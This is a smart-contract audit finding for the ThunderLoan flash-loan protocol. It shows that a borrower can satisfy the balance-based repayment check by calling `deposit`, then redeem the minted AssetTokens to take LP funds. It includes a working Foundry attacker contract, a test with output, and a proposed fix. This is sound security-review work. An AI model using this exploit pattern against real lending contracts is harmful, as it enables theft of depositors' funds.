# [H-02] A flash loan can be "repaid" with `deposit` instead of `repay`, allowing theft of LP funds

**Target:** `src/protocol/ThunderLoan.sol` — `flashloan`, `deposit`
**Severity:** High (Impact: High · Likelihood: High)

## Summary

`ThunderLoan::flashloan` verifies repayment only by comparing the `AssetToken`
balance before and after the callback. It does not check _how_ the funds came back.
`ThunderLoan::deposit` moves tokens into the same `AssetToken` and, in addition,
mints `AssetTokens` to the caller. An attacker can "repay" the loan by calling
`deposit` inside the callback: the check passes and the attacker keeps
`AssetTokens` backed by money that was never theirs. They then call `redeem` and
walk away with the LPs' funds, having paid only the fee out of pocket.

## Root cause

The only repayment condition is the `AssetToken` balance:

```solidity
    function flashloan(address receiverAddress, IERC20 token, uint256 amount, bytes calldata params) external {
        AssetToken assetToken = s_tokenToAssetToken[token];
@>      uint256 startingBalance = IERC20(token).balanceOf(address(assetToken));
        ...
        receiverAddress.functionCall(/* executeOperation(...) */);

@>      uint256 endingBalance = token.balanceOf(address(assetToken));
@>      if (endingBalance < startingBalance + fee) {
            revert ThunderLoan__NotPaidBack(startingBalance + fee, endingBalance);
        }
        s_currentlyFlashLoaning[token] = false;
    }
```

Two public functions increase that balance, with the exact same line:

```solidity
    function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
        ...
@>      assetToken.mint(msg.sender, mintAmount);
        ...
@>      token.safeTransferFrom(msg.sender, address(assetToken), amount);
    }

    function repay(IERC20 token, uint256 amount) public {
        if (!s_currentlyFlashLoaning[token]) {
            revert ThunderLoan__NotCurrentlyFlashLoaning();
        }
        AssetToken assetToken = s_tokenToAssetToken[IERC20(token)];
@>      token.safeTransferFrom(msg.sender, address(assetToken), amount);
    }
```

From `flashloan`'s point of view, depositing `amount + fee` during the callback is
indistinguishable from calling `repay`. The difference is that `deposit` mints
`AssetTokens` to the caller, and `deposit` does not check whether a flash loan is in
progress.

## Impact

1. The attacker takes a flash loan of `amount`.
2. In `executeOperation`, they call `deposit(token, amount + fee)` instead of `repay`.
3. The `AssetToken` balance rises to `startingBalance + fee`: the check passes.
4. The attacker receives `AssetTokens` worth `amount + fee`, even though `amount`
   was borrowed from the LPs.
5. After the flash loan, they call `redeem` and withdraw the underlying.

Result: the attacker takes `amount` of the LPs' money while contributing only the
fee. The attack can be repeated until the `AssetToken` is drained. LPs lose their
**principal**, not just their yield.

## Likelihood

High. Anyone can execute it; it only requires a receiver contract and the flash loan
fee. It does not depend on market conditions or on any owner action.

## Proof of Concept

The test uses the `ThunderLoanTest` setup (an LP deposits 1,000 tokenA). An attacker
contract borrows 50 tokenA, "repays" via `deposit`, and then redeems all of its
`AssetTokens`. The attacker, who only contributed the fee (0.15), ends with ~50.157
tokenA, and the LPs' `AssetToken` balance drops from 1,000 to ~950.

Add to the end of `test/unit/ThunderLoanTest.t.sol` (plus the `IERC20` import):

```solidity
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

    function test_depositInsteadOfRepayStealsFunds() public setAllowedToken hasDeposits {
        uint256 amountToBorrow = 50e18;
        uint256 fee = thunderLoan.getCalculatedFee(tokenA, amountToBorrow);

        DepositOverRepay attacker = new DepositOverRepay(address(thunderLoan));
        tokenA.mint(address(attacker), fee); // the attacker only provides the fee

        AssetToken assetToken = thunderLoan.getAssetFromToken(tokenA);
        uint256 poolBefore = tokenA.balanceOf(address(assetToken));

        vm.startPrank(user);
        thunderLoan.flashloan(address(attacker), tokenA, amountToBorrow, "");
        attacker.redeemMoney();
        vm.stopPrank();

        console.log("Attacker contributed (fee):", fee);
        console.log("Attacker ends with:        ", tokenA.balanceOf(address(attacker)));
        console.log("AssetToken before:         ", poolBefore);
        console.log("AssetToken after:          ", tokenA.balanceOf(address(assetToken)));

        assertGt(tokenA.balanceOf(address(attacker)), amountToBorrow + fee);
    }
}

contract DepositOverRepay {
    ThunderLoan thunderLoan;
    IERC20 s_token;

    constructor(address _thunderLoan) {
        thunderLoan = ThunderLoan(_thunderLoan);
    }

    function executeOperation(address token, uint256 amount, uint256 fee, address, bytes calldata)
        external
        returns (bool)
    {
        s_token = IERC20(token);
        // "Repays" the loan with deposit instead of repay
        IERC20(token).approve(address(thunderLoan), amount + fee);
        thunderLoan.deposit(IERC20(token), amount + fee);
        return true;
    }

    function redeemMoney() external {
        thunderLoan.redeem(s_token, type(uint256).max);
    }
}
```

```bash
forge test --mt test_depositInsteadOfRepayStealsFunds -vv
```

```
[PASS] test_depositInsteadOfRepayStealsFunds()
  Attacker contributed (fee): 150000000000000000
  Attacker ends with:         50157185829891086986
  AssetToken before:          1000000000000000000000
  AssetToken after:           949992814170108913014
```

## Recommended Mitigation

Prevent `deposit` from being used while a flash loan is in progress for that token,
so the only way to repay is `repay`:

```diff
    function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
+       if (s_currentlyFlashLoaning[token]) {
+           revert ThunderLoan__CurrentlyFlashLoaning();
+       }
        AssetToken assetToken = s_tokenToAssetToken[token];
```

A more robust alternative is to stop relying on the balance: have `flashloan` itself
pull `amount + fee` from the receiver with `safeTransferFrom` at the end of the loan,
instead of checking whether the balance increased through any path.
